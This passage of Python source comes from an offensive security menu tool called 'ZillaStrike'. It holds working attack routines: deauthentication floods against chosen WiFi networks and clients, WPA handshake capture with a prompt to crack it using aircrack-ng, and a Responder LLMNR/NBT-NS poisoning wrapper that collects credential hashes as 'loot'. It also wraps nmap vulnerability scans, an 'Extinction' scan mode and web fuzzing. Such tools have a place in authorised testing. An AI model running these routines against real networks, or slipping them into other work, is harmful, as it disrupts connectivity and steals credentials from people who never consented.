            stdscr.refresh(); curses.doupdate()
        elif action == "scan_pick":
            # Always scan on managed interface (wlan0)
            show_msg(stdscr, f"Scanning on {scan_if}...", 7)
            nets = scan_networks(scan_if)
            if not nets or nets[0].startswith("No net") or nets[0].startswith("Scan error"):
                show_msg(stdscr, nets[0] if nets else "No networks found", 7)
                continue
            target = pick_list(stdscr, "Nearby Networks", nets)
            if not target: continue
            ssid, chan, bssid = parse_net_entry(target)
            net_action = pick_list(stdscr, f"Target: {ssid}", [
                ("Deauth Broadcast (100 pkts)", "deauth100"),
                ("Deauth Broadcast (30 sec)", "deauth30"),
                ("Deauth Client (pick target)", "deauth_client"),
                ("Capture Handshake", "hs"),
                ("Copy BSSID Info", "info"),
            ])
            if not net_action: continue
            if net_action == "info":
                curses.endwin()
                print(f"\n\033[1;31m[ZillaStrike]\033[0m Network Info")
                print(f"  SSID:    {ssid}")
                print(f"  BSSID:   {bssid}")
                print(f"  Channel: {chan or 'unknown'}")
                print(f"\nPress any key...")
                wait_key()
                stdscr.refresh(); curses.doupdate()
                continue
            _ifaces = get_wifi_ifaces(); _mon, _has_mon = find_mon_iface(_ifaces)
            if not _has_mon:
                show_msg(stdscr, "Enable Monitor Mode first!", 7)
                continue
            set_channel(_mon, chan)
            if net_action == "deauth100":
                run_cmd(stdscr, f"sudo aireplay-ng -D --deauth 100 -a {bssid} {_mon}", "wifi/deauths", f"deauth_{ssid}", 90)
            elif net_action == "deauth30":
                run_cmd(stdscr, f"sudo timeout 30 aireplay-ng -D --deauth 0 -a {bssid} {_mon}", "wifi/deauths", f"deauth_{ssid}", 35)
            elif net_action == "deauth_client":
                show_msg(stdscr, f"Scanning clients on {ssid} (10s)...", 7)
                clients = scan_clients(_mon, bssid, chan, 10)
                if not clients:
                    show_msg(stdscr, "No clients found on this network", 7)
                else:
                    client_opts = [(f"{c}", c) for c in clients] + [("All clients (broadcast)", "all")]
                    target_client = pick_list(stdscr, f"Deauth from {ssid}", client_opts)
                    if target_client:
                        if target_client == "all":
                            run_cmd(stdscr, f"sudo aireplay-ng -D --deauth 100 -a {bssid} {_mon}", "wifi/deauths", f"deauth_{ssid}", 90)
                        else:
                            run_cmd(stdscr, f"sudo aireplay-ng -D --deauth 100 -a {bssid} -c {target_client} {_mon}", "wifi/deauths", f"deauth_{ssid}_{target_client.replace(':','')}", 90)
            elif net_action == "hs":
                cap = loot_path("wifi/handshakes", f"handshake_{ssid}")
                set_channel(_mon, chan)
                curses.endwin()
                print(f"\n\033[1;31m[ZillaStrike]\033[0m Handshake capture for {ssid}")
                print(f"  BSSID: {bssid}  CH: {chan}  Mon: {_mon}\n")
                # Start airodump detached
                subprocess.run("sudo pkill -f airodump-ng 2>/dev/null", shell=True)
                time.sleep(0.5)
                dump_proc = subprocess.Popen(
                    f"sudo airodump-ng --bssid {bssid} -w {cap} --channel {chan or '1'} --write-interval 1 {_mon} >/tmp/zs_airodump.log 2>&1",
                    shell=True, preexec_fn=os.setsid)
                time.sleep(3)
                # Deauth via pty.spawn (needs real terminal) with timeout safety
                deauth_script = f"""#!/bin/bash
for i in 1 2 3; do
    echo -e "\\033[1;34m[Deauth burst $i/3]\\033[0m"
    sudo aireplay-ng -D --deauth 30 -a {bssid} {_mon}
    sleep 5
done
echo -e "\\033[1;32m[+] Waiting 20s for handshake...\\033[0m"
sleep 20
"""
                with open("/tmp/zs_deauth_q.sh", 'w') as f: f.write(deauth_script)
                os.chmod("/tmp/zs_deauth_q.sh", 0o755)
                try:
                    pty.spawn(["bash", "/tmp/zs_deauth_q.sh"])
                except KeyboardInterrupt:
                    print(f"\n\033[1;33m[*] Stopped\033[0m")
                except OSError:
                    pass
                subprocess.run("sudo pkill -f airodump-ng 2>/dev/null", shell=True)
                time.sleep(1)
                caps = glob.glob(f"{cap}*.cap")
                if caps:
                    r = subprocess.run(f"sudo aircrack-ng {caps[0]} 2>&1 | head -20",
                        shell=True, capture_output=True, text=True, timeout=10)
                    if "1 handshake" in r.stdout.lower():
                        print(f"\033[1;32m[+] WPA HANDSHAKE CAPTURED: {caps[0]}\033[0m")
                    else:
                        print(f"\033[1;33m[*] Saved {caps[0]} — no handshake yet\033[0m")
                print(f"\nPress any key...")
                wait_key()
                stdscr.refresh(); curses.doupdate()
        elif action == "deauth_guided":
            _ifaces = get_wifi_ifaces(); _mon, _has_mon = find_mon_iface(_ifaces)
            if not _has_mon:
                show_msg(stdscr, "Enable Monitor Mode first!", 7)
                continue
            # Scan on managed iface, attack on monitor iface
            show_msg(stdscr, f"Scanning on {scan_if}...", 7)
            nets = scan_networks(scan_if)
            if not nets or nets[0].startswith("No net") or nets[0].startswith("Scan error"):
                show_msg(stdscr, nets[0] if nets else "No networks found", 7)
                continue
            target = pick_list(stdscr, "Pick Target to Deauth", nets)
            if not target: continue
            ssid, chan, bssid = parse_net_entry(target)
            pkt = pick_list(stdscr, f"Deauth {ssid}", [
                ("100 packets (broadcast)", "100"),
                ("Continuous 30 sec (broadcast)", "0"),
                ("Pick Client to Deauth", "client"),
            ])
            if not pkt: continue
            set_channel(_mon, chan)
            if pkt == "client":
                show_msg(stdscr, f"Scanning clients on {ssid} (10s)...", 7)
                clients = scan_clients(_mon, bssid, chan, 10)
                if not clients:
                    show_msg(stdscr, "No clients found on this network", 7)
                else:
                    target_client = pick_list(stdscr, f"Deauth from {ssid}",
                        [(f"{c}", c) for c in clients])
                    if target_client:
                        run_cmd(stdscr, f"sudo aireplay-ng -D --deauth 100 -a {bssid} -c {target_client} {_mon}", "wifi/deauths", f"deauth_{ssid}_{target_client.replace(':','')}", 90)
            elif pkt == "0":
                run_cmd(stdscr, f"sudo timeout 30 aireplay-ng -D --deauth 0 -a {bssid} {_mon}", "wifi/deauths", f"deauth_{ssid}", 35)
            else:
                run_cmd(stdscr, f"sudo aireplay-ng -D --deauth {pkt} -a {bssid} {_mon}", "wifi/deauths", f"deauth_{ssid}", 90)
        elif action == "handshake":
            # Re-detect monitor mode fresh (don't rely on stale loop state)
            _ifaces = get_wifi_ifaces()
            _mon, _has_mon = find_mon_iface(_ifaces)
            if not _has_mon:
                show_msg(stdscr, "Enable Monitor Mode first!", 7)
                continue
            show_msg(stdscr, f"Scanning on {scan_if}...", 7)
            nets = scan_networks(scan_if)
            if not nets or nets[0].startswith("No net") or nets[0].startswith("Scan error"):
                show_msg(stdscr, nets[0] if nets else "No networks found", 7)
                continue
            target = pick_list(stdscr, "Capture Handshake From", nets)
            if not target: continue
            ssid, chan, bssid = parse_net_entry(target)
            cap = loot_path("wifi/handshakes", f"handshake_{ssid}")
            set_channel(_mon, chan)
            # Drop to raw terminal for full handshake capture
            curses.endwin()
            print(f"\n\033[1;31m[ZillaStrike]\033[0m Capturing handshake for {ssid}")
            print(f"  BSSID:   {bssid}")
            print(f"  Channel: {chan}")
            print(f"  Monitor: {_mon}")
            print(f"  Capture: {cap}")
            print(f"\n\033[1;33m[*] Running airodump-ng + deauth attack\033[0m")
            print(f"\033[1;33m[*] Watch for 'WPA handshake:' in airodump output\033[0m")
            print(f"\033[1;33m[*] Ctrl+C to stop when captured (or wait for timeout)\033[0m\n")
            # Run airodump in a detached process writing to file,
            # then run deauth interactively so user sees output
            # Start airodump-ng detached (writes capture files, no terminal needed)
            subprocess.run("sudo pkill -f airodump-ng 2>/dev/null", shell=True)
            time.sleep(0.5)
            dump_log = "/tmp/zs_airodump.log"
            dump_proc = subprocess.Popen(
                f"sudo airodump-ng --bssid {bssid} -w {cap} --channel {chan or '1'} --write-interval 1 {_mon} >{dump_log} 2>&1",
                shell=True, preexec_fn=os.setsid)
            time.sleep(3)
            # Verify airodump is running
            r_check = subprocess.run("pgrep -f airodump-ng", shell=True, capture_output=True, text=True)
            if not r_check.stdout.strip():
                print(f"\033[1;31m[!] airodump-ng failed to start\033[0m")
                try:
                    with open(dump_log) as f: print(f.read()[-500:])
                except: pass
            else:
                print(f"\033[1;32m[+] airodump-ng capturing in background (PID {r_check.stdout.strip().split()[0]})\033[0m\n")
                # Deauth via pty.spawn (needs real terminal) with timeout safety
                deauth_script = f"""#!/bin/bash
for i in 1 2 3 4 5; do
    echo ""
    echo -e "\\033[1;34m========== Deauth burst $i/5 ==========\\033[0m"
    sudo aireplay-ng -D --deauth 30 -a {bssid} {_mon}
    echo -e "\\033[1;33m[*] Waiting for clients to reconnect...\\033[0m"
    sleep 8
done
echo ""
echo -e "\\033[1;32m[+] Deauth complete — waiting 30s for handshake capture...\\033[0m"
sleep 30
echo -e "\\033[1;32m[+] Done.\\033[0m"
"""
                script_path = "/tmp/zs_deauth.sh"
                with open(script_path, 'w') as f: f.write(deauth_script)
                os.chmod(script_path, 0o755)
                try:
                    pty.spawn(["bash", script_path])
                except KeyboardInterrupt:
                    print(f"\n\033[1;33m[*] Stopped by user\033[0m")
                except OSError:
                    pass
            # Stop airodump
            subprocess.run("sudo pkill -f airodump-ng 2>/dev/null", shell=True)
            time.sleep(1)
            # Check if capture file was created
            caps = glob.glob(f"{cap}*.cap")
            if caps:
                print(f"\n\033[1;32m[+] Capture saved: {caps[0]}\033[0m")
                r = subprocess.run(f"sudo aircrack-ng {caps[0]} 2>&1 | head -20",
                    shell=True, capture_output=True, text=True, timeout=10)
                if "1 handshake" in r.stdout.lower():
                    print(f"\033[1;32m[+] WPA HANDSHAKE CAPTURED!\033[0m")
                    print(f"\033[1;32m[+] Crack with: aircrack-ng -w <wordlist> {caps[0]}\033[0m")
                else:
                    print(f"\033[1;33m[*] Capture file saved but no handshake detected yet\033[0m")
                    print(f"\033[1;33m[*] Try again — move closer or target busy clients\033[0m")
            else:
                print(f"\n\033[1;31m[!] No capture file created\033[0m")
            print(f"\nPress any key...")
            wait_key()
            stdscr.refresh(); curses.doupdate()

# ── Responder ─────────────────────────────────────────
def responder_menu(stdscr):
    """Responder — LLMNR/NBT-NS/mDNS poisoner to capture hashes.
    Ported from Hackazillarex's WiFi Pineapple Pager payload."""

    RESPONDER_DIR = "/opt/responder"

    # ── Warning ──
    if not confirm(stdscr, "Launch Responder?"):
        return

    # ── Interface Selection ──
    iface_choice = pick_list(stdscr, "Responder - Interface", [
        ("wlan0 (WiFi)", "wlan0"),
        ("eth0 (Ethernet)", "eth0"),
        ("wlan1 (USB WiFi)", "wlan1"),
    ])
    if not iface_choice:
        return
    iface = iface_choice

    # ── Responder Options ──
    mode_choice = pick_list(stdscr, "Responder Mode", [
        ("Default (analyze)", "default"),
        ("Aggressive (-w -d -F)", "aggressive"),
    ])
    if not mode_choice:
        return

    # ── Drop to raw terminal ──
    curses.endwin()

    ts = datetime.datetime.now().strftime("%Y-%m-%d_%H%M%S")
    loot_dir = f"{LOOT_DIR}/responder"
    session_dir = f"{loot_dir}/session_{ts}"
    os.makedirs(session_dir, exist_ok=True)

    def plog(color, msg):
        colors = {"red": "31", "green": "32", "blue": "34", "yellow": "33"}
        c = colors.get(color, "37")
        print(f"\033[1;{c}m{msg}\033[0m")
        sys.stdout.flush()

    plog("red", "")
    plog("red", "  ╔═══════════════════════════════╗")
    plog("red", "  ║   Responder v1.0              ║")
    plog("red", "  ║   by Hackazillarex            ║")
    plog("red", "  ╚═══════════════════════════════╝")
    plog("blue", f"  Interface : {iface}")
    plog("blue", f"  Mode      : {mode_choice}")
    plog("blue", f"  Session   : {session_dir}")
    print()

    # ── Check for Responder install ──
    if not os.path.isfile(f"{RESPONDER_DIR}/Responder.py"):
        plog("yellow", "[*] Responder not found — installing...")
        try:
            r = subprocess.run(
                ["sudo", "git", "clone", "https://github.com/lgandx/Responder",
                 RESPONDER_DIR],
                capture_output=True, text=True, timeout=120)
            if os.path.isfile(f"{RESPONDER_DIR}/Responder.py"):
                plog("green", "[+] Responder installed")
            else:
                plog("red", "[!] Clone failed — check network")
                print("\nPress any key...")
                wait_key()
                return
        except subprocess.TimeoutExpired:
            plog("red", "[!] Clone timed out")
            print("\nPress any key...")
            wait_key()
            return
        except Exception as e:
            plog("red", f"[!] Install error: {e}")
            print("\nPress any key...")
            wait_key()
            return

    # ── Check aioquic dependency ──
    try:
        subprocess.run(["python3", "-c", "import aioquic"],
                       capture_output=True, check=True)
    except (subprocess.CalledProcessError, FileNotFoundError):
        plog("yellow", "[*] Installing aioquic dependency...")
        r = subprocess.run("sudo pip install aioquic --break-system-packages 2>&1",
                           shell=True, capture_output=True, text=True, timeout=120)
        try:
            subprocess.run(["python3", "-c", "import aioquic"],
                           capture_output=True, check=True)
            plog("green", "[+] aioquic installed")
        except:
            plog("red", "[!] Failed to install aioquic — aborting")
            print("\nPress any key...")
            wait_key()
            return

    # ── Clean old Responder logs ──
    resp_logs = f"{RESPONDER_DIR}/logs"
    if os.path.isdir(resp_logs):
        for f in os.listdir(resp_logs):
            fp = os.path.join(resp_logs, f)
            try: os.remove(fp)
            except: pass
    os.makedirs(resp_logs, exist_ok=True)

    # ── Build command ──
    cmd = ["python3", f"{RESPONDER_DIR}/Responder.py", "-I", iface]
    if mode_choice == "aggressive":
        cmd += ["-w", "-d", "-F"]

    logfile = f"{session_dir}/responder_console.log"

    # ── Start Responder ──
    plog("blue", f"[*] Starting Responder on {iface}...")
    plog("yellow", "[*] Press Ctrl+C to stop and collect loot\n")

    try:
        # Use pty.spawn to give Responder a real pseudo-terminal
        pty.spawn(cmd)
    except KeyboardInterrupt:
        plog("blue", "\n[*] Stopping Responder...")
        plog("green", "[+] Responder stopped")
    except OSError:
        pass  # pty exits with OSError when child terminates

    # Copy Responder's own logs to session dir
    if os.path.isdir(resp_logs):
        for f in os.listdir(resp_logs):
            try: shutil.copy2(os.path.join(resp_logs, f), session_dir)
            except: pass

    # ── Count captured hashes ──
    hash_count = 0
    for f in os.listdir(session_dir):
        fp = os.path.join(session_dir, f)
        if os.path.isfile(fp) and f.endswith(".txt") and not f.startswith("Analyzer"):
            try:
                with open(fp) as hf:
                    hash_count += sum(1 for line in hf if line.strip())
            except: pass

    if hash_count > 0:
        plog("green", f"[+] Captured {hash_count} hash(es)!")
    else:
        plog("yellow", "[*] No hashes captured this session")

    plog("green", f"[+] Loot saved to: {session_dir}")

    # ── Show captured hashes summary ──
    if hash_count > 0:
        print()
        plog("blue", "── Captured Hashes ──")
        for f in sorted(os.listdir(session_dir)):
            fp = os.path.join(session_dir, f)
            if f.endswith(".txt") and not f.startswith("Analyzer") and f != "responder_console.log":
                try:
                    with open(fp) as hf:
                        lines = [l.strip() for l in hf if l.strip()]
                    if lines:
                        plog("green", f"  {f}: {len(lines)} entries")
                        for line in lines[:5]:
                            print(f"    {line[:80]}")
                        if len(lines) > 5:
                            print(f"    ... and {len(lines)-5} more")
                except: pass

    print("\nPress any key...")
    wait_key()
    stdscr.refresh(); curses.doupdate()

# ── BLE ────────────────────────────────────────────────
def ble_menu(stdscr):
    action = pick_list(stdscr, "BLE Scan", [
        ("Scan BLE Devices (10s)", "scan"),
        ("Device Info", "info"),
        ("Bluetooth ON", "on"),
        ("Bluetooth OFF", "off"),
    ])
    if not action: return
    if action == "scan":
        # Power on + reset controller, wait for it to initialize, then scan
        scan_script = (
            "echo '[BLE] Powering on controller...' && "
            "sudo hciconfig hci0 up 2>/dev/null; "
            "sudo hciconfig hci0 reset 2>/dev/null; "
            "sleep 1; "
            "echo '[BLE] Starting LE scan (10s)...' && "
            "sudo timeout 10 btmgmt find -l 2>/dev/null || "
            "sudo timeout 10 hcitool lescan 2>/dev/null || "
            "bluetoothctl --timeout 10 scan on 2>/dev/null; "
            "echo '' && echo '[BLE] Discovered devices:' && "
            "bluetoothctl devices 2>/dev/null"
        )
        run_cmd(stdscr, scan_script, "ble", "ble_scan", 20)
    elif action == "info":
        run_cmd_quick(stdscr, "bluetoothctl show 2>/dev/null; echo ''; hciconfig hci0 2>/dev/null")
    elif action == "on":
        run_cmd_quick(stdscr, "sudo hciconfig hci0 up 2>/dev/null && bluetoothctl power on && echo '[OK] Bluetooth ON'")
    elif action == "off":
        run_cmd_quick(stdscr, "bluetoothctl power off && sudo hciconfig hci0 down 2>/dev/null && echo '[OK] Bluetooth OFF'")

# ── Nmap ───────────────────────────────────────────────
def nmap_menu(stdscr):
    global HISTORY
    action = pick_list(stdscr, "Nmap Scanner", [
        ("Quick Scan (top 100)", "quick"),
        ("Full Port Scan", "full"),
        ("OS Detection", "os"),
        ("Service/Version Scan", "service"),
        ("Vuln Script Scan", "vuln"),
        ("Scan Local Network", "local"),
        ("Recent Targets", "recent"),
    ])
    if not action: return
    if action == "local":
        subnet = get_my_subnet()
        run_cmd(stdscr, f"nmap -T4 -F {subnet}", "nmap", f"local_{subnet}", 120)
        return
    if action == "recent":
        if not HISTORY.get("targets"):
            show_msg(stdscr, "No recent targets", 7); return
        target = pick_list(stdscr, "Recent Targets", HISTORY["targets"])
        if not target: return
    else:
        target = get_input(stdscr, "Target IP/host")
        if not target: return
    add_history(HISTORY, "targets", target)
    cmds = {"quick": f"nmap -T4 -F {target}", "full": f"nmap -T4 -p- {target}",
            "os": f"sudo nmap -O {target}", "service": f"nmap -sV {target}",
            "vuln": f"nmap --script vuln {target}", "recent": f"nmap -T4 -F {target}"}
    run_cmd(stdscr, cmds.get(action, cmds["quick"]), "nmap", target, 300)

# ── ZillaScan ──────────────────────────────────────────
def zillascan_menu(stdscr):
    global HISTORY
    mode = pick_list(stdscr, "ZillaScan", [
        ("Recon Mode", "recon"),
        ("Discovery Mode", "discovery"),
        ("Red Team Mode", "redteam"),
        ("Extinction Mode", "extinction"),
    ])
    if not mode: return
    target = get_input(stdscr, "Target domain")
    if not target: return
    add_history(HISTORY, "domains", target)
    # Check if zillascan exists and what args it takes
    curses.endwin()
    print(f"\n\033[1;31m[ZillaStrike]\033[0m Running ZillaScan ({mode}) on {target}")
    print(f"\033[1;33m[This can take several minutes]\033[0m\n")
    # Map scan mode to loot category
    loot_cat = {"recon": "recon", "discovery": "vuln", "redteam": "vuln", "extinction": "vuln"}.get(mode, "recon")
    outfile = loot_path(loot_cat, f"zs_{mode}_{target}")
    sys.stdout.flush()
    if mode == "extinction":
        # Extinction has interactive prompts (risk acceptance + callback setup)
        # Run directly without tee so input() works — save output after
        print(f"\033[1;31m[Extinction mode is interactive — follow the prompts]\033[0m\n")
        try: subprocess.run(f"PYTHONUNBUFFERED=1 zillascan --mode extinction --yes {target}",
                           shell=True, timeout=1800)
        except subprocess.TimeoutExpired: print(f"\n\033[1;33m[Timeout 30min]\033[0m")
        except KeyboardInterrupt: print(f"\n\033[1;33m[Stopped]\033[0m")
        # Try to find ZillaScan's own report files
        subprocess.run(f"cp -v /tmp/*{target}* {os.path.dirname(outfile)}/ 2>/dev/null", shell=True)
    else:
        # Non-interactive modes — pipe through tee for live output + save
        cmd = f"PYTHONUNBUFFERED=1 stdbuf -oL zillascan --mode {mode} --yes {target} 2>&1 | tee {outfile}"
        try: subprocess.run(cmd, shell=True, timeout=600)
        except subprocess.TimeoutExpired: print(f"\n\033[1;33m[Timeout 10min]\033[0m")
        except KeyboardInterrupt: print(f"\n\033[1;33m[Stopped]\033[0m")
    # Check if output was captured
    try:
        sz = os.path.getsize(outfile)
        if sz == 0:
            os.remove(outfile)
            print(f"\n\033[1;33m[No output captured — checking for reports...]\033[0m")
            # Look for any recent report files
            subprocess.run(f"ls -lt ~/loot/recon/*{target}* /tmp/*{target}* 2>/dev/null | head -5", shell=True)
        else:
            print(f"\n\033[1;32m[Saved {sz} bytes → {outfile}]\033[0m")
    except: pass
    print(f"\n\033[1;31m[ZillaStrike]\033[0m Press any key...")
    wait_key()
    stdscr.refresh(); curses.doupdate()

# ── Web Recon ──────────────────────────────────────────
def webrecon_menu(stdscr):
    global HISTORY
    action = pick_list(stdscr, "Web Recon", [
        ("Subdomain Enum (subfinder)", "subfinder"),
        ("HTTP Probe (httpx)", "httpx"),
        ("Get All URLs (gau)", "gau"),
        ("theHarvester", "harvester"),
        ("WhatWeb Fingerprint", "whatweb"),
        ("WAF Detection", "wafw00f"),
        ("Recent Domains", "recent"),
    ])
    if not action: return
    if action == "recent":
        if not HISTORY.get("domains"):
            show_msg(stdscr, "No recent domains", 7); return
        target = pick_list(stdscr, "Recent Domains", HISTORY["domains"])
        if not target: return
    else:
        target = get_input(stdscr, "Domain/URL")
        if not target: return
    add_history(HISTORY, "domains", target)
    cmds = {
        "subfinder": f"subfinder -d {target}",
        "httpx": f"subfinder -d {target} -silent | httpx",
        "gau": f"gau {target}",
        "harvester": f"theHarvester -d {target} -b dnsdumpster,crtsh",
        "whatweb": f"whatweb {target}",
        "wafw00f": f"wafw00f {target}",
        "recent": f"subfinder -d {target}",
    }
    run_cmd(stdscr, cmds[action], "recon", target, 300)

# ── Vuln Scan ──────────────────────────────────────────
def vulnscan_menu(stdscr):
    global HISTORY
    action = pick_list(stdscr, "Vuln Scan (Nuclei)", [
        ("Scan URL", "scan"),
        ("Update Templates", "update"),
        ("Recent URLs", "recent"),
    ])
    if not action: return
    if action == "update":
        run_cmd_quick(stdscr, "nuclei -update-templates"); return
    if action == "recent":
        if not HISTORY.get("urls"):
            show_msg(stdscr, "No recent URLs", 7); return
        target = pick_list(stdscr, "Recent URLs", HISTORY["urls"])
        if not target: return
    else:
        target = get_input(stdscr, "Target URL")
        if not target: return
    add_history(HISTORY, "urls", target)
    run_cmd(stdscr, f"nuclei -u {target}", "vuln", target, 600)

# ── Fuzzing ────────────────────────────────────────────

def _detect_wildcard(target):
    """Probe target to detect wildcard and WAF catch-all responses.

    Sends 3 random paths (catches redirect wildcards) plus 3 common
    wordlist paths (catches WAF blanket blocks like 403-for-everything).
    Returns (is_wildcard, exclude_lengths) where exclude_lengths is a
    comma-separated string of body sizes to pass to --exclude-length.
    """
    import random, string
    sizes = {}  # status_code -> list of sizes
    # Random paths — detect true wildcard (e.g. 301 catch-all)
    probes = []
    for _ in range(3):
        probes.append(''.join(random.choices(string.ascii_lowercase, k=12)))
    # Common wordlist paths — detect WAF blanket blocks (e.g. 403 on all)
    probes.extend(["admin", "config", "backup"])
    for path in probes:
        url = f"{target.rstrip('/')}/{path}"
        try:
            result = subprocess.run(
                ["curl", "-sk", "-o", "/dev/null", "-w",
                 "%{http_code} %{size_download}", url],
                capture_output=True, text=True, timeout=10)
            parts = result.stdout.strip().split()
            if len(parts) == 2:
                code, size = parts[0], int(parts[1])
                sizes.setdefault(code, []).append(size)
        except Exception:
            pass
    # Any status code where all probes returned the same body size = noise
    wc_sizes = set()
    for code, sz_list in sizes.items():
        if len(sz_list) >= 2 and len(set(sz_list)) == 1 and sz_list[0] > 0:
            wc_sizes.add(sz_list[0])
    if wc_sizes:
        return True, ",".join(str(s) for s in sorted(wc_sizes))
    return False, ""

# Built-in 219-entry web directory wordlist (gzip+base64)
_FUZZ_WORDLIST_B64 = (
    "H4sIAM6TFWsC/01US7LkJhDc911aE/YNHDET4c1sfIEJBCUJNz9TIHXffrKg9cILMhOJX2UVLOYSWmxO"
    "m99pcdk+ud7s95Qr08LOt1zvMZxOgASfWrW07L4N+Pb3j7++T3WPhL6XOJqxlkVUFSNyOVpSibqAyAE4"
    "Ey2n2Oww+OIQHs+Ur0Tfx0E2H5h+micP8Q82+vljiY6Mbd3gaGRc9GniUo4ylZdW59/itX07/5j0J6ho"
    "W/4VwmG4gXo7aDX22cuHhFasuYa809p9cGSNPZjs7h/6A+catpCNQjbHkoUrFsz4NeOfNM4zZcdx/Pwv"
    "GYGAG6dGtpjEgWzNIi5HgyBeEX3Y5YwcazbVQTUzYDXC5FZyvPZ94qKHdLyZHhr4JIfYCUnUhkXgZMjG"
    "fQmhz9k5RHMs5uWIsW0gzS3Xqn8Uf+m6Q2HGy8QSWGgzp8fJF8CXLmmnjdmRJghDEJhi7ZG2Vmivphz+"
    "vzAF+GAT4PckuGqf0KHQkSPT0RD80Vpxoy7JR7NjUR938slqCx1l8mH8SI5fE5cxd0r13actD/j0pJmg"
    "/xvXZAIh/SNhwa/aBGA5wV6NGw1pBubelISGRdEkHKcq+42lzZRHGGqAcWV4FblVD+OjF0sxr1q1Mbuu"
    "3sSchvXxLTAi8UUJ+7xmqAn1/+semVFzBaWI7eYms0zG9cmoCIT0FRpafM9bANmxxSihkisiBqEcSvWn"
    "aQzO4xqVviJcqoxp/KGlvRrkjvJBiJUDa7FVjrkp6XIfEjAujmLuFVebal5zk7lCzgCUr9jqC8YKm2oP"
    "kK2YA+p4FAb59oaoJ7ab9Bg5+2jkq3UZPWTmZv0gojcJJ2g+7fqh4eIKiigAM6THiRWiKcMK1RgHzwWv"
    "jj46WHzbFOH/rtxgx70jUgTfwe/wQXzsZTggl9m1BD786H7WnbxhWyS0MiCo3bcQKGRBQbdTxqeD4f1A"
    "dHRafnIC5oB+NYh54LiivYxLPEmow40BkA2FqSB0cnKoLpg3DDq94wxkvPIXr9ruxx5Sn0HQqGvwbfPl"
    "3Y40TcI8//SkFVeqvuAX5pTHrDWI/71yszeeNJU1p/vz112FHqUMHvdrDND0oNVitfsbyWqfxJIGAAA=")

def _ensure_fuzz_wordlist():
    """Extract built-in fuzzing wordlist if no system wordlists exist."""
    builtin = "/tmp/zs_webdirs.txt"
    if os.path.isfile(builtin):
        return builtin
    try:
        import gzip as _gz, base64 as _b64
        raw = _gz.decompress(_b64.b64decode(_FUZZ_WORDLIST_B64))
        with open(builtin, 'wb') as f:
            f.write(raw)
        return builtin
    except:
        return None

def fuzz_menu(stdscr):
    global HISTORY
    action = pick_list(stdscr, "Fuzzing", [
        ("ffuf — Dir/File Fuzz", "ffuf"),
        ("ffuf — Subdomain Fuzz", "ffuf_vhost"),
        ("Gobuster — Dir Scan", "gobdir"),
        ("Gobuster — DNS Subdomain", "gobdns"),
        ("Gobuster — VHost Scan", "gobvhost"),
        ("Install Wordlists", "install_wl"),
        ("Upload Custom Wordlist", "upload_wl"),
    ])
    if not action: return

    # ── Upload custom wordlist ──
    if action == "upload_wl":
        show_upload_wordlist(stdscr, "/usr/share/wordlists")
        return

    # ── Install wordlists option ──
    if action == "install_wl":
        curses.endwin()
        plog("blue", "\n[*] Installing wordlists (dirb + seclists-small)...")
        plog("yellow", "[*] This may take a few minutes...\n")
        try:
            subprocess.run("sudo apt install -y dirb 2>&1 | tail -5",
                           shell=True, timeout=120)
            plog("green", "[+] dirb wordlists installed")
        except Exception as e:
            plog("red", f"[!] Install error: {e}")
        print("\nPress any key...")
        wait_key()
        stdscr.refresh(); curses.doupdate()
        return

    # ── Check tool installed ──
    tool_name = "ffuf" if action.startswith("ffuf") else "gobuster"
    if not shutil.which(tool_name):
        curses.endwin()
        plog("red", f"\n[!] {tool_name} not found!")
        plog("blue", f"    sudo apt install {tool_name}")
        print("\nPress any key...")
        wait_key()
        stdscr.refresh(); curses.doupdate()
        return

    # ── Get target ──  (keep prompts short for 320px screen)
    if action == "gobdns":
        prompt = "Domain"
    elif action in ("ffuf_vhost", "gobvhost"):
        prompt = "URL http://IP"
    else:
        prompt = "URL http://IP"
    target = get_input(stdscr, prompt)
    if not target: return
    target = target.strip()
    # Auto-add http:// if missing for URL-based modes
    if action not in ("gobdns",) and not target.startswith("http"):
        target = f"http://{target}"
    add_history(HISTORY, "urls", target)

    # ── Discover wordlists ──
    wl_opts = []
    # Always offer built-in first
    builtin_wl = _ensure_fuzz_wordlist()
    if builtin_wl:
        wl_opts.append(("Built-in (219 common paths)", builtin_wl))
    # Search for system wordlists
    wl_search = [
        "/usr/share/wordlists/dirb",
        "/usr/share/wordlists/dirbuster",
        "/usr/share/wordlists/seclists",
        "/usr/share/wordlists",
    ]
    seen = set()
    for d in wl_search:
        if os.path.isdir(d):
            for f in sorted(os.listdir(d)):
                fp = os.path.join(d, f)
                if f.endswith(".txt") and os.path.isfile(fp) and f not in seen:
                    seen.add(f)
                    label = f"{os.path.basename(d)}/{f}"
                    wl_opts.append((label, fp))
    # Cap for small screen
    wl_opts = wl_opts[:20]

    wl = pick_list(stdscr, "Wordlist", wl_opts)
    if not wl: return
    if not os.path.isfile(wl):
        show_msg(stdscr, f"Wordlist not found!", 7)
        return

    # ── Pick extensions for dir fuzzing ──
    extensions = ""
    if action in ("ffuf", "gobdir"):
        ext_choice = pick_list(stdscr, "File Extensions", [
            ("Web (.php,.html,.txt,.js)", ".php,.html,.txt,.js"),
            ("Backup (.bak,.old,.zip,.gz)", ".bak,.old,.zip,.gz"),
            ("API (.json,.xml,.yaml)", ".json,.xml,.yaml"),
            ("None (dirs only)", "none"),
        ])
        if not ext_choice: return
        if ext_choice != "none":
            extensions = ext_choice

    # ── ffuf calibration / filter ──
    fc = "404"
    use_ac = True  # auto-calibrate on by default
    if action.startswith("ffuf"):
        fc_choice = pick_list(stdscr, "Wildcard Filter", [
            ("Auto-Calibrate (recommended)", "ac"),
            ("Manual: hide 404 only", "404"),
            ("Manual: hide 404,403", "404,403"),
            ("Manual: hide 404,403,500", "404,403,500"),
            ("No filter (show all)", "none"),
        ])
        if not fc_choice: return
        if fc_choice == "ac":
            use_ac = True; fc = ""
        elif fc_choice == "none":
            use_ac = False; fc = ""
        else:
            use_ac = False; fc = fc_choice

    # ── Pre-detect wildcard for gobuster modes ──
    wc_detected = False
    wc_sizes = ""
    if action.startswith("gob"):
        wc_detected, wc_sizes = _detect_wildcard(target)
        if wc_detected:
            curses.endwin()
            plog("yellow", f"[WC] Wildcard detected — exclude-length: {wc_sizes}")
            curses.doupdate()
        else:
            curses.endwin()
            plog("green", "[WC] No wildcard detected")
            curses.doupdate()

    # ── Build command ──
    if action == "ffuf":
        fuzz_url = target if "FUZZ" in target else f"{target.rstrip('/')}/FUZZ"
        cmd = f"ffuf -u {fuzz_url} -w {wl} -t 10 -c"
        if use_ac:
            cmd += " -ac"
        elif fc:
            cmd += f" -mc all -fc {fc}"
        if extensions:
            cmd += f" -e {extensions}"
    elif action == "ffuf_vhost":
